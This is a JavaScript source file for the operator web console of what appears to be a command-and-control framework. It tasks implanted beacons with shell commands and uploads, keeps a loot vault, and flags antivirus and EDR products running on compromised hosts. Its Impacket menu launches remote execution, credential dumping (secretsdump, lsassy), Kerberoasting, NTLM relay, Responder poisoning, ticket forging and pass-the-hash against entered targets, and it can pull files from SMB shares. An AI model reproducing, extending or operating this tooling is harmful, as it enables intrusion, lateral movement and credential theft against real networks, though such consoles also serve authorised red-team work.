  {key: "beacon", label: "Beacon", icon: "sliders", items: [
    {icon: "sliders", label: "Beacon config", key: "b",
     sub: "Sleep, jitter, profile and persistence",
     act: "actClose();showBeaconConfig()"},
    {icon: "gem", label: "Loot vault", key: "l",
     sub: "Everything collected, per beacon",
     act: "actClose();showLootViewer()"},
    {icon: "doc", label: "Agent log", key: "g",
     sub: "This beacon's own task log, newest last",
     act: "actClose();showAgentLog()"},
    {icon: "help", label: "Command reference", key: "h",
     sub: "Every beacon verb, with its syntax",
     act: "actClose();showHelp()"},
  ]},
];

function actGroupBar(){
  return ACT_GROUPS.map(g =>
    '<button type="button" class="act-group" data-act-group="'+g.key+'"'
    + ' onclick="showActionGroup(\''+g.key+'\', this)">'
    + ico(g.icon) + '<span>'+g.label+'</span>'
    + ico("chevron", "act-caret") + '</button>').join("");
}

function actAnchor(key){
  return document.querySelector('.toolbar [data-act-group="'+key+'"]');
}

// The one outside-click listener a group menu installs, kept so closing
// takes it away again: without this, every open left a listener behind
// that only the next outside click removed.
let _actCloser = null;

/** Close whatever group menu is open; return `key`'s button, for a caller
 *  that needs somewhere to hang its own menu. */
function actClose(key){
  const menu = document.getElementById("act-menu");
  if(menu) menu.remove();
  document.querySelectorAll(".act-group.open")
    .forEach(b => b.classList.remove("open"));
  if(_actCloser){
    document.removeEventListener("click", _actCloser);
    _actCloser = null;
  }
  return key ? actAnchor(key) : null;
}

function showActionGroup(key, btn){
  const open = btn && btn.classList.contains("open");
  actClose();
  if(open) return;
  const group = ACT_GROUPS.filter(g => g.key === key)[0];
  const anchor = btn || actAnchor(key);
  if(!group || !anchor) return;
  const menu = document.createElement("div");
  menu.id = "act-menu";
  menu.className = "act-menu";
  menu.innerHTML = '<div class="act-menu-head">' + ico(group.icon)
    + '<span>' + group.label + '</span></div>'
    + group.items.map(it =>
        '<button type="button" class="act-item" onclick="'+it.act+'">'
        + ico(it.icon)
        + '<span class="act-text"><span class="act-label">'+it.label+'</span>'
        + '<span class="act-sub">'+it.sub+'</span></span>'
        + '<span class="act-key">Alt+'+it.key.toUpperCase()+'</span>'
        + '</button>').join("");
  anchor.classList.add("open");
  const bar = anchor.parentElement;
  bar.appendChild(menu);
  // Placed against the button rather than against the bar: the bar is a
  // wrapping flex row, so an absolutely positioned child's static
  // position is wherever the wrap left off.
  menu.style.left = Math.max(6, Math.min(anchor.offsetLeft,
      Math.max(6, bar.clientWidth - menu.offsetWidth - 6))) + "px";
  _actCloser = function(e){
    if(e.target.closest("#act-menu") || e.target.closest(".act-group")) return;
    actClose();
  };
  document.addEventListener("click", _actCloser);
}

// The Alt chords the menus advertise. One listener, and it returns before
// looking at anything unless Alt alone is held: every flow this page had
// before is a bare key inside an input -- Tab, Enter, Escape and the
// arrows in the command line, Enter in the token prompt -- and none of
// them is touched. preventDefault, because Alt+F on macOS would otherwise
// put a `ƒ` on the command line as well.
document.addEventListener("keydown", function(e){
  if(!e.altKey || e.ctrlKey || e.metaKey) return;
  if(!selectedAgent) return;
  // Both spellings, because they disagree by platform: with Alt held,
  // macOS reports e.key as the character the chord would have typed --
  // Alt+F is "\u0192", not "f" -- while Windows and Linux report the
  // letter. e.code is the physical key and is the same on all three.
  const typed = (e.key || "").toLowerCase();
  for(let gi = 0; gi < ACT_GROUPS.length; gi++){
    const items = ACT_GROUPS[gi].items;
    for(let ii = 0; ii < items.length; ii++){
      const want = items[ii].key;
      if(typed !== want && e.code !== "Key" + want.toUpperCase()) continue;
      e.preventDefault();
      actRun(ACT_GROUPS[gi].key, want);
      return;
    }
  }
});

/** Run one entry by the keys that name it. The menu's own markup calls the
 *  action inline; a shortcut has no element to click, so it clicks the
 *  entry the menu would have built -- one path, not two. */
function actRun(groupKey, itemKey){
  const bar = document.querySelector("#content .toolbar");
  if(!bar) return;
  actClose();
  showActionGroup(groupKey, actAnchor(groupKey));
  const menu = document.getElementById("act-menu");
  if(!menu) return;
  const group = ACT_GROUPS.filter(g => g.key === groupKey)[0];
  let at = -1;
  group.items.forEach((it, i) => { if(it.key === itemKey) at = i; });
  const buttons = menu.querySelectorAll(".act-item");
  if(at >= 0 && buttons[at]) buttons[at].click();
}

function colorizeOutput(text){
  let s = esc(text);
  s = s.replace(/^(total\s+\d+)$/gm, '<span style="color:var(--text2)">$1</span>');
  s = s.replace(/^(d[rwxsStT-]{9})/gm, '<span style="color:var(--red)">$1</span>');
  s = s.replace(/^(-[rwxsStT-]{9})/gm, '<span style="color:var(--green)">$1</span>');
  s = s.replace(/^((?:\/[\w._-]+)+\/?)/gm, '<span style="color:var(--yellow)">$1</span>');
  s = s.replace(/((?:\d{1,3}\.){3}\d{1,3}(?::\d+)?)/g, '<span style="color:var(--yellow)">$1</span>');
  s = s.replace(/\b(root|SYSTEM|Administrator)\b/g, '<span style="color:var(--red);font-weight:700">$1</span>');
  s = s.replace(/\b(LISTEN|ESTABLISHED|CONNECTED)\b/g, '<span style="color:var(--green)">$1</span>');
  s = s.replace(/\b(CLOSE_WAIT|TIME_WAIT|FIN_WAIT\w*)\b/g, '<span style="color:var(--orange)">$1</span>');
  s = s.replace(/\b(ERROR|FAILED|denied|refused|Permission denied)\b/gi, '<span style="color:#ff6666;font-weight:700">$1</span>');
  return s;
}

function renderHistoryEntry(h){
  const term = document.getElementById("terminal");
  if(!term) return;
  const full = h.cmd + (h.args ? " " + h.args : "");
  let html = '<div class="t-cmd"><span style="color:var(--yellow)">'+esc(h.cmd)+'</span>';
  if(h.args) html += ' <span style="color:var(--text)">'+esc(h.args)+'</span>';
  html += '</div>';
  if(h.status==="pending"||h.status===null){
    html += '<div class="t-pending">'+ico("hourglass")+' waiting for agent...</div>';
  } else if(h.status==="ok"){
    html += '<div class="t-output">'+colorizeOutput(h.output||"(no output)")+'</div>';
  } else {
    html += '<div class="t-error">'+colorizeOutput(h.output||"(error)")+'</div>';
  }
  term.innerHTML += html;
}

async function sendCmd(){
  const input = document.getElementById("cmd-input");
  const raw = input.value.trim();
  if(!raw || !selectedAgent) return;
  input.value = "";
  cmdHistory.push(raw);
  cmdIdx = -1;

  const parts = raw.split(/\s+/);
  const cmd = parts[0];
  let args = parts.slice(1).join(" ");
  let data = "";

  if(cmd==="upload" && parts.length>=2){
    const fileInput = document.createElement("input");
    fileInput.type = "file";
    fileInput.onchange = async () => {
      const file = fileInput.files[0];
      if(!file) return;
      const buf = await file.arrayBuffer();
      const b64 = btoa(String.fromCharCode(...new Uint8Array(buf)));
      await api("/api/agents/"+selectedAgent+"/task",{method:"POST",body:JSON.stringify({cmd,args,data:b64})});
      pollHistory(selectedAgent);
    };
    fileInput.click();
    return;
  }

  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST",
    body:JSON.stringify({cmd,args,data})
  });
  pollHistory(selectedAgent);
}

async function pollHistory(id){
  if(id !== selectedAgent) return;
  const hist = await api("/api/agents/"+id+"/history");
  const term = document.getElementById("terminal");
  if(!term) return;
  term.innerHTML = '<div class="t-system">Session opened with '+esc(id)+'</div>';
  hist.forEach(h => renderHistoryEntry(h));
  term.scrollTop = term.scrollHeight;
  refreshAgents();
}

// ── The favicon, animated from the artwork's own frames ──
//
// `static/logo.gif` pulses its eyes, USB stick, beret badge and fur rim from
// dim to bright and back. `/static/favicon-frames-64.png` holds those eight
// frames side by side at 64 px, and this plays them at the GIF's own timing,
// so nothing here needs to know where the eyes are or paint a glow of its
// own. A test fails if FAVICON_FRAMES disagrees with the strip.
const FAVICON_STRIP = "/static/favicon-frames-64.png";
const FAVICON_FRAMES = 8;
const FAVICON_FRAME_MS = 180;   // the GIF's own timing

function animateFavicon(){
  const link = document.getElementById("favicon");
  if(!link || !window.HTMLCanvasElement) return;
  const size = 64;
  const canvas = document.createElement("canvas");
  canvas.width = canvas.height = size;
  const ctx = canvas.getContext("2d");
  if(!ctx) return;

  const strip = new Image();
  strip.onerror = () => {};   // the static href above stays; nothing breaks
  strip.onload = () => {
    // The cursor is an index this loop increments, not a function of the
    // clock: a frame that runs late is shown late rather than skipped.
    let frame = 0;
    const draw = () => {
      // Nothing is drawn while the tab is hidden. A favicon nobody can
      // see is not worth five frames a second, and this runs for as long
      // as the console is open -- which for an operator is all day.
      if(document.hidden){ setTimeout(draw, 1000); return; }

      ctx.clearRect(0, 0, size, size);
      ctx.drawImage(strip, frame * size, 0, size, size, 0, 0, size, size);
      try {
        link.href = canvas.toDataURL("image/png");
      } catch(e) {
        return;   // a tainted canvas would throw once and for ever
      }
      frame = (frame + 1) % FAVICON_FRAMES;
      setTimeout(draw, FAVICON_FRAME_MS);
    };
    draw();
  };
  strip.src = FAVICON_STRIP;
}

animateFavicon();

function esc(s){
  if(s==null) return "";
  return String(s).replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;").replace(/'/g,"&#39;");
}

// ── Icons ──
// One drawing per name, in the sprite at the top of <body>; this returns
// the markup that references it. Every caller passes a literal or a key
// out of a fixed map in this file -- nothing a beacon reported ever
// reaches `name`, which is why it is not escaped here.
const _icoSaid = {};
// What an unknown name draws: visible to an operator, impossible to
// miss in a review, and never the name itself.
const ICO_FALLBACK = "warn";
function ico(name, cls){
  // A sprite fails silently: a misspelt name draws nothing at all and the
  // row merely looks a little bare, which is how a typo survives a review.
  // So it is reported, once per name, where the operator's console shows it.
  //
  // And it is not drawn either. `name` is a literal at almost every call
  // site -- but not at `fbRenderList` and `fbShowDetail`, which take it
  // from FB_ICONS keyed by the file type THE BEACON REPORTED. A property
  // read on an object literal walks Object.prototype, so a beacon
  // answering `"type": "constructor"` handed this function the Object
  // constructor and `function Object() { [native code] }` went into an
  // href. No quote can come out of Object.prototype, so nothing escaped
  // the attribute -- but "there is no context in which a file name is
  // code" is the rule this page is held to
  // (software/tests/test_file_browser_handlers.py), and an attribute
  // built out of a beacon's string is that shape. `fbIconFor` closes the
  // lookup; this closes the helper, for every caller that comes later.
  const known = /^[a-z0-9-]+$/.test(name)
                && !!document.getElementById("i-" + name);
  if(!known){
    if(!_icoSaid[name]){
      _icoSaid[name] = 1;
      console.error("icon sprite has no #i-" + name);
    }
    name = ICO_FALLBACK;
  }
  return '<svg class="ico' + (cls ? " "+cls : "") + '" aria-hidden="true">'
    + '<use href="#i-' + name + '"></use></svg>';
}

function timeSince(iso){
  if(!iso) return "never";
  const d = (Date.now()-new Date(iso).getTime())/1000;
  if(d<60) return Math.floor(d)+"s ago";
  if(d<3600) return Math.floor(d/60)+"m ago";
  if(d<86400) return Math.floor(d/3600)+"h ago";
  return Math.floor(d/86400)+"d ago";
}

function formatUptime(s){
  if(s<60) return s+"s";
  if(s<3600) return Math.floor(s/60)+"m";
  if(s<86400) return Math.floor(s/3600)+"h "+Math.floor((s%3600)/60)+"m";
  return Math.floor(s/86400)+"d "+Math.floor((s%86400)/3600)+"h";
}

// ── Side panel ──
let panelPollTimer = null;

function openPanel(title, content, layout){
  const panel = document.getElementById("side-panel");
  const body = document.getElementById("panel-body");
  const titleEl = document.getElementById("panel-title");
  titleEl.textContent = title;
  body.innerHTML = content;
  body.classList.remove("pivot-layout");
  if(layout === "pivot") body.classList.add("pivot-layout");
  panel.classList.add("open");
}

function closePanel(){
  document.getElementById("side-panel").classList.remove("open");
  fbVisible = false;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }
  if(logPollTimer){ clearInterval(logPollTimer); logPollTimer=null; }
  stopPivotAnim();
}

// ── Resizer ──
(function(){
  let startX, startW, resizer, panel;
  document.addEventListener("mousedown", e => {
    if(!e.target.closest("#resizer")) return;
    resizer = document.getElementById("resizer");
    panel = document.getElementById("side-panel");
    if(!panel.classList.contains("open")) return;
    startX = e.clientX;
    startW = panel.offsetWidth;
    resizer.classList.add("active");
    document.body.style.cursor = "col-resize";
    document.body.style.userSelect = "none";
    const onMove = ev => { panel.style.width = Math.max(200, startW - (ev.clientX - startX))+"px"; };
    const onUp = () => {
      resizer.classList.remove("active");
      document.body.style.cursor = "";
      document.body.style.userSelect = "";
      document.removeEventListener("mousemove", onMove);
      document.removeEventListener("mouseup", onUp);
    };
    document.addEventListener("mousemove", onMove);
    document.addEventListener("mouseup", onUp);
  });
})();

// ── Quick commands ──
async function quickCmd(cmd, args, toPanel){
  if(!selectedAgent) return;
  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST", body:JSON.stringify({cmd, args, data:""})
  });
  if(toPanel){
    openPanel(toPanel, '<div class="t-pending">Waiting for agent...</div>');
    if(panelPollTimer) clearInterval(panelPollTimer);
    panelPollTimer = setInterval(() => pollPanelResult(cmd, args, toPanel), 1500);
  }
  pollHistory(selectedAgent);
}

async function pollPanelResult(cmd, args, title){
  if(!selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const matches = hist.filter(h => h.cmd===cmd && h.args===args);
  const last = matches[matches.length-1];
  if(!last || last.status==="pending" || last.status===null) return;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }
  const body = document.getElementById("panel-body");
  if(!body) return;
  if(last.status==="ok"){
    body.innerHTML = '<div class="t-output">'+esc(last.output||"(no output)")+'</div>';
  } else {
    body.innerHTML = '<div class="t-error">'+esc(last.output||"(error)")+'</div>';
  }
}

// ── Process listing with AV/EDR detection ──
const EDR_DB = [
  {re:/MsMpEng|MpCmdRun|NisSrv|SecurityHealthService|WinDefend/i, name:"Windows Defender", cat:"av", sev:"med"},
  {re:/MsSense|SenseCncProxy|SenseIR/i, name:"Defender for Endpoint (EDR)", cat:"edr", sev:"high"},
  {re:/cb\.exe|CbDefense|CbOsQueryExt|cbdaemon|cbagentd|CarbonBlack/i, name:"Carbon Black", cat:"edr", sev:"high"},
  {re:/CrowdStrike|CSFalcon|csagent|falconhost|falcon-sensor|CSAgent/i, name:"CrowdStrike Falcon", cat:"edr", sev:"high"},
  {re:/SentinelOne|SentinelAgent|sentinelctl|SentinelHelper/i, name:"SentinelOne", cat:"edr", sev:"high"},
  {re:/cortex|traps|Traps|CyvrFsFlt|CyveraService|PanGPS/i, name:"Palo Alto Cortex XDR", cat:"edr", sev:"high"},
  {re:/elastic-agent|elastic-endpoint|filebeat|metricbeat|winlogbeat/i, name:"Elastic EDR", cat:"edr", sev:"high"},
  {re:/xagt|xagtnotif|FireEye|MandiantAgent|HXService/i, name:"Trellix/FireEye HX", cat:"edr", sev:"high"},
  {re:/cylance|CylanceSvc|CyProtectDrv|CyOptics/i, name:"Cylance", cat:"edr", sev:"high"},
  {re:/tanium|TaniumClient|TaniumCX/i, name:"Tanium", cat:"edr", sev:"high"},
  {re:/qualys|QualysAgent/i, name:"Qualys", cat:"edr", sev:"med"},
  {re:/rapid7|ir_agent/i, name:"Rapid7 InsightAgent", cat:"edr", sev:"high"},
  {re:/LTSvc|LTTray|ScreenConnect|ConnectWise/i, name:"ConnectWise/ScreenConnect", cat:"rmm", sev:"med"},
  {re:/kavp|avp\.exe|avpui|KES\w/i, name:"Kaspersky", cat:"av", sev:"high"},
  {re:/bdagent|vsserv|EPSecurityService|bdntwrk/i, name:"Bitdefender", cat:"av", sev:"med"},
  {re:/savservice|SophosAgent|SophosClean|SophosMTR|hmpalert|sophos/i, name:"Sophos", cat:"edr", sev:"high"},
  {re:/mcshield|McAfee|masvc|mfemms|mfefire|mfevtps/i, name:"McAfee/Trellix", cat:"av", sev:"med"},
  {re:/eset_nod|ekrn|egui|ERAAgent/i, name:"ESET", cat:"av", sev:"med"},
  {re:/avast|AvastSvc|aswEngSrv|aswToolsSvc/i, name:"Avast", cat:"av", sev:"low"},
  {re:/avgnt|avguard|AVGSvc/i, name:"AVG", cat:"av", sev:"low"},
  {re:/f-secure|fshoster|fsav|fsdevcon|WithSecure/i, name:"WithSecure/F-Secure", cat:"av", sev:"med"},
  {re:/symantec|ccSvcHst|Rtvscan|SepMasterService|smc\.exe|SEP\w/i, name:"Symantec SEP", cat:"av", sev:"med"},
  {re:/splunkd|splunk-|SplunkForwarder/i, name:"Splunk (SIEM)", cat:"siem", sev:"high"},
  {re:/ossec|wazuh/i, name:"Wazuh/OSSEC", cat:"siem", sev:"high"},
  {re:/snort|suricata/i, name:"Snort/Suricata (IDS)", cat:"ids", sev:"high"},
  {re:/auditd|auditctl|aureport/i, name:"Linux Audit", cat:"audit", sev:"med"},
  {re:/osquery/i, name:"osquery", cat:"audit", sev:"med"},
  {re:/sysmon|Sysmon64/i, name:"Sysmon", cat:"audit", sev:"high"},
  {re:/logrhythm|LogRhythm/i, name:"LogRhythm (SIEM)", cat:"siem", sev:"high"},
  {re:/nessus|nessusd/i, name:"Nessus Scanner", cat:"scanner", sev:"med"},
  {re:/clamd|clamscan|freshclam/i, name:"ClamAV", cat:"av", sev:"low"},
  {re:/WireShark|dumpcap|tshark/i, name:"Wireshark (Capture)", cat:"forensic", sev:"med"},
  {re:/velociraptor/i, name:"Velociraptor (DFIR)", cat:"forensic", sev:"high"},
  {re:/GRR|grr_agent/i, name:"GRR (DFIR)", cat:"forensic", sev:"high"},
];

const EDR_CAT_LABELS = {
  edr:"EDR", av:"AV", siem:"SIEM", ids:"IDS/IPS", audit:"Audit",
  scanner:"Scanner", forensic:"DFIR", rmm:"RMM"
};
const EDR_SEV_COLORS = {
  high:{bg:"rgba(255,50,50,0.15)",fg:"#ff5555"},
  med:{bg:"rgba(255,165,0,0.12)",fg:"#ffaa33"},
  low:{bg:"rgba(255,215,0,0.1)",fg:"#ffd700"}
};

function detectEDR(line){
  const hits = [];
  for(const e of EDR_DB){
    if(e.re.test(line)) hits.push(e);
  }
  return hits;
}

async function showProcs(){
  if(!selectedAgent) return;
  const procsCmd = 'ps aux 2>/dev/null || tasklist /v';
  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST", body:JSON.stringify({cmd:"shell", args:procsCmd, data:""})
  });
  openPanel("Processes", '<div class="t-pending">Waiting for agent...</div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollProcsResult(procsCmd), 1500);
  pollHistory(selectedAgent);
}

async function pollProcsResult(procsCmd){
  if(!selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const matches = hist.filter(h => h.cmd==="shell" && h.args===procsCmd);
  const last = matches[matches.length-1];
  if(!last || last.status==="pending" || last.status===null) return;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }
  const body = document.getElementById("panel-body");
  if(!body) return;
  if(last.status!=="ok"){ body.innerHTML='<div class="t-error">'+esc(last.output||"(error)")+'</div>'; return; }
  const info = await api("/api/agents/"+selectedAgent);
  const pid = info && Number.isInteger(info.pid) && info.pid > 0 ? String(info.pid) : null;
  const lines = (last.output||"").split("\n");

  const detectedTools = new Map();
  const flaggedLines = [];
  let beaconLine = null;

  for(const line of lines){
    if(!line.trim()) continue;
    const isBeacon = pid && line.match(new RegExp("(^|\\s)"+pid+"(\\s|$)"));
    const hits = detectEDR(line);
    if(isBeacon) beaconLine = line;
    hits.forEach(h => { if(!detectedTools.has(h.name)) detectedTools.set(h.name, h); });
    flaggedLines.push({line, isBeacon, hits});
  }

  let html = '';
  if(detectedTools.size > 0 || beaconLine){
    html += '<div class="proc-summary">';
    if(detectedTools.size > 0){
      html += '<div class="proc-alert"><span class="proc-alert-ico">'+ico("shield")+'</span><span class="proc-alert-title">Security Tools Detected ('+detectedTools.size+')</span></div>';
      html += '<div class="proc-detections">';
      for(const [name, e] of detectedTools){
        const sc = EDR_SEV_COLORS[e.sev];
        const catLabel = EDR_CAT_LABELS[e.cat]||e.cat;
        html += '<div class="proc-det" style="border-left:3px solid '+sc.fg+'">'
          +'<span class="proc-det-name">'+esc(name)+'</span>'
          +'<span class="proc-det-tag" style="background:'+sc.bg+';color:'+sc.fg+'">'+catLabel+'</span>'
          +'<span class="proc-det-sev" style="color:'+sc.fg+'">'+e.sev+'</span>'
          +'</div>';
      }
      html += '</div>';
    }
    if(beaconLine){
      html += '<div class="proc-beacon-info">'+ico("rec")+' Beacon PID '+esc(pid)+' found in process list</div>';
    }
    html += '</div>';
  }

  html += '<div class="proc-list">';
  const headerLine = flaggedLines.length > 0 && /^\s*(USER|PID|Image Name|%CPU|Name)/i.test(flaggedLines[0].line);
  for(let i=0; i<flaggedLines.length; i++){
    const {line, isBeacon, hits} = flaggedLines[i];
    if(i===0 && headerLine){
      html += '<div class="proc-line proc-header">'+esc(line)+'</div>';
      continue;
    }
    let cls = "proc-line";
    let suffix = "";
    if(isBeacon){ cls += " proc-beacon"; suffix = ' <span class="proc-tag beacon">BEACON</span>'; }
    if(hits.length){
      cls += " proc-flagged";
      suffix += hits.map(h => {
        const sc = EDR_SEV_COLORS[h.sev];
        return ' <span class="proc-tag" style="background:'+sc.bg+';color:'+sc.fg+'">'+esc(h.name)+'</span>';
      }).join("");
    }
    html += '<div class="'+cls+'">'+esc(line)+suffix+'</div>';
  }
  html += '</div>';
  body.innerHTML = html;
}

// ── AV/EDR enumeration ──
function runAvEnum(){
  showAvEnumDialog();
}

// ── Impacket menu ──
function showImpacketMenu(btn){
  let menu = document.getElementById("ipk-menu");
  if(menu){ menu.remove(); return; }
  menu = document.createElement("div");
  menu.id = "ipk-menu";
  menu.className = "nxc-menu";
  let html = '<div class="nxc-title">Impacket Tools</div>';
  html += '<div class="nxc-section">Target</div>';
  html += '<div class="nxc-host-pick">';
  html += '<input id="ipk-target" placeholder="IP or hostname" style="width:100%;padding:3px 6px;background:var(--bg2);color:var(--text);border:1px solid var(--border);border-radius:3px;font-size:11px">';
  html += '</div>';
  html += '<div class="nxc-host-pick" style="display:flex;gap:4px">';
  html += '<input id="ipk-user" placeholder="user" style="flex:1;padding:3px 6px;background:var(--bg2);color:var(--text);border:1px solid var(--border);border-radius:3px;font-size:11px">';
  html += '<input id="ipk-pass" placeholder="pass / hash" type="password" style="flex:1;padding:3px 6px;background:var(--bg2);color:var(--text);border:1px solid var(--border);border-radius:3px;font-size:11px">';
  html += '</div>';
  html += '<div class="nxc-host-pick"><label style="font-size:10px;color:var(--text2)"><input type="checkbox" id="ipk-hash"> Pass-the-Hash (-hashes)</label></div>';
  html += '<div class="nxc-section">Execution</div>';
  html += '<button onclick="ipkRun(\'psexec\')">PsExec (SYSTEM shell)</button>';
  html += '<button onclick="ipkRun(\'wmiexec\')">WMIExec (stealthier)</button>';
  html += '<button onclick="ipkRun(\'smbexec\')">SMBExec (no binary drop)</button>';
  html += '<button onclick="ipkRun(\'atexec\')">AtExec (scheduled task)</button>';
  html += '<button onclick="ipkRun(\'dcomexec\')">DcomExec (DCOM lateral)</button>';
  html += '<div class="nxc-section">Credential Dumping</div>';
  html += '<button onclick="ipkRun(\'secretsdump\')">SecretsDump (SAM/LSA/NTDS)</button>';
  html += '<button onclick="ipkRun(\'lsassy\')">Lsassy (LSASS remote)</button>';
  html += '<div class="nxc-section">Enumeration</div>';
  html += '<button onclick="ipkRun(\'samrdump\')">SAMRDump (users/groups)</button>';
  html += '<button onclick="ipkRun(\'lookupsid\')">LookupSID (SID enum)</button>';
  html += '<button onclick="ipkRun(\'reg\')">Reg.py (remote registry)</button>';
  html += '<button onclick="ipkRun(\'GetADUsers\')">GetADUsers</button>';
  html += '<button onclick="ipkRun(\'GetUserSPNs\')">GetUserSPNs (Kerberoast)</button>';
  html += '<button onclick="ipkRun(\'GetNPUsers\')">GetNPUsers (AS-REP roast)</button>';
  html += '<div class="nxc-section">Relay & Coercion</div>';
  html += '<button onclick="showRelayKingDialog()">'+ico("crown")+' RelayKing (relay audit)</button>';
  html += '<button onclick="showResponderDialog()">'+ico("antenna")+' Responder (poison)</button>';
  html += '<button onclick="ipkRun(\'ntlmrelayx\')">NTLMRelayx</button>';
  html += '<button onclick="ipkRun(\'smbserver\')">SMBServer (share files)</button>';
  html += '<button onclick="ipkRun(\'ticketer\')">Ticketer (golden/silver)</button>';
  html += '<div class="nxc-section">SMBLoot (runs on beacon, no packages needed)</div>';
  html += '<button onclick="smblootRun(\'shares\')">List Shares</button>';
  html += '<button onclick="smblootRun(\'ls\')">Browse Share (ls)</button>';
  html += '<button onclick="smblootRun(\'tree\')">Tree (recursive)</button>';
  html += '<button onclick="smblootRun(\'cat\')">Read File (cat)</button>';
  html += '<button onclick="smblootRun(\'get\')">Download File (get)</button>';
  html += '<div class="nxc-host-pick" style="margin-top:4px"><input id="smbloot-share" placeholder="Share (e.g. C$, Users, SYSVOL)" style="width:48%;padding:3px 6px;background:var(--bg2);color:var(--text);border:1px solid var(--border);border-radius:3px;font-size:11px"><input id="smbloot-path" placeholder="Path (e.g. Windows\\System32)" style="width:48%;margin-left:4%;padding:3px 6px;background:var(--bg2);color:var(--text);border:1px solid var(--border);border-radius:3px;font-size:11px"></div>';
  html += '<div class="nxc-note">Pure-Python SMB2 — runs directly on beacon, zero dependencies.</div>';
  html += '<div class="nxc-section">Custom</div>';
  html += '<div class="nxc-custom"><input id="ipk-custom" placeholder="e.g. secretsdump.py domain/user:pass@target" style="width:100%"><button onclick="ipkCustomRun()">Run</button></div>';
  html += '<div class="nxc-note">Runs on C2 server (not beacon). Requires Docker container.</div>';
  menu.innerHTML = html;
  btn.parentElement.style.position = "relative";
  btn.parentElement.appendChild(menu);
  document.addEventListener("click", function closeIpk(e){
    if(!e.target.closest("#ipk-menu") && !e.target.closest("[onclick*=showImpacketMenu]")){
      const m = document.getElementById("ipk-menu");
      if(m) m.remove();
      document.removeEventListener("click", closeIpk);
    }
  });
}

function ipkBuildAuth(){
  const user = document.getElementById("ipk-user")?.value?.trim() || "";
  const pass = document.getElementById("ipk-pass")?.value?.trim() || "";
  const isHash = document.getElementById("ipk-hash")?.checked;
  if(!user) return "";
  if(isHash && pass) return user + " -hashes :" + pass;
  if(pass) return user + ":" + pass;
  return user;
}

async function ipkRun(tool){
  const target = document.getElementById("ipk-target")?.value?.trim();
  if(!target){ toast("warn","Impacket","Enter target IP/hostname",3000); return; }
  const auth = ipkBuildAuth();
  document.getElementById("ipk-menu")?.remove();

  const cmdMap = {
    psexec: "impacket-psexec",
    wmiexec: "impacket-wmiexec",
    smbexec: "impacket-smbexec",
    atexec: "impacket-atexec",
    dcomexec: "impacket-dcomexec",
    secretsdump: "impacket-secretsdump",
    lsassy: "lsassy",
    samrdump: "impacket-samrdump",
    lookupsid: "impacket-lookupsid",
    reg: "impacket-reg",
    GetADUsers: "impacket-GetADUsers",
    GetUserSPNs: "impacket-GetUserSPNs",
    GetNPUsers: "impacket-GetNPUsers",
    ntlmrelayx: "impacket-ntlmrelayx",
    smbserver: "impacket-smbserver SHARE /tmp/share",
    ticketer: "impacket-ticketer",
  };
  const binary = cmdMap[tool] || "impacket-"+tool;
  const fullCmd = auth ? binary + " " + auth + "@" + target : binary + " " + target;
  toast("info","Impacket","Running: "+tool+" → "+target,4000);
  await api("/api/server/exec", {
    method:"POST",
    body:JSON.stringify({cmd: fullCmd, tool: tool})
  });
  openPanel("Impacket: "+tool, '<div class="t-pending">Running '+esc(tool)+' against '+esc(target)+'...</div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollServerExec(tool), 2000);
}

function ipkCustomRun(){
  const args = document.getElementById("ipk-custom")?.value?.trim();
  if(!args){ toast("warn","Impacket","Enter command",3000); return; }
  document.getElementById("ipk-menu")?.remove();
  toast("info","Impacket","Running: "+args,4000);
  api("/api/server/exec", {
    method:"POST",
    body:JSON.stringify({cmd: args, tool: "custom"})
  });
  openPanel("Impacket: custom", '<div class="t-pending">Running command...</div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollServerExec("custom"), 2000);
}

async function pollServerExec(tool){
  const result = await api("/api/server/exec/result");
  if(!result || result.status === "running") return;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }
  const body = document.getElementById("panel-body");
  if(!body) return;
  if(result.status === "ok"){
    body.innerHTML = '<div class="t-output">'+esc(result.output||"(no output)")+'</div>';
  } else {
    body.innerHTML = '<div class="t-error">'+esc(result.output||"(error)")+'</div>';
  }
}

// ── SMBLoot (beacon-side, no packages) ──
function smblootRun(action){
  const target = document.getElementById("ipk-target")?.value?.trim();
  const user = document.getElementById("ipk-user")?.value?.trim();
  const pass = document.getElementById("ipk-pass")?.value?.trim();
  const isHash = document.getElementById("ipk-hash")?.checked;
  if(!target||!user||!pass){ toast("warn","SMBLoot","Enter target, user, and pass/hash",3000); return; }
  const share = document.getElementById("smbloot-share")?.value?.trim()||"";
  const path = document.getElementById("smbloot-path")?.value?.trim()||"";
  document.getElementById("ipk-menu")?.remove();
  let args = target+" "+user+" "+pass;
  if(action==="shares"){
    args += " . shares";
  } else if(action==="ls"){
    args += " . ls "+(share||"C$")+(path?" "+path:"");
  } else if(action==="tree"){
    args += " . tree "+(share||"C$")+(path?" "+path:"");
  } else if(action==="cat"){
    if(!share||!path){ toast("warn","SMBLoot","Enter share and file path",3000); return; }
    args += " . cat "+share+" "+path;
  } else if(action==="get"){
    if(!share||!path){ toast("warn","SMBLoot","Enter share and file path",3000); return; }
    args += " . get "+share+" "+path;
  }
  toast("info","SMBLoot","Running "+action+" on "+target,4000);
  sendCmd("smbloot "+args);
}

// ── AV/EDR Remote Enum (server-side via Impacket) ──
function showAvEnumDialog(){
  document.getElementById("nxc-menu")?.remove();
  document.getElementById("ipk-menu")?.remove();
  const overlay = document.createElement("div");
  overlay.className = "loot-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  const panel = document.createElement("div");
  panel.className = "loot-panel";
  panel.style.minWidth = "360px";
  panel.innerHTML = '<h2>'+ico("shield")+' Remote AV/EDR Enumeration</h2>'
    +'<button class="loot-close" title="Close" onclick="this.closest(\'.loot-overlay\').remove()">'+ico("close")+'</button>'
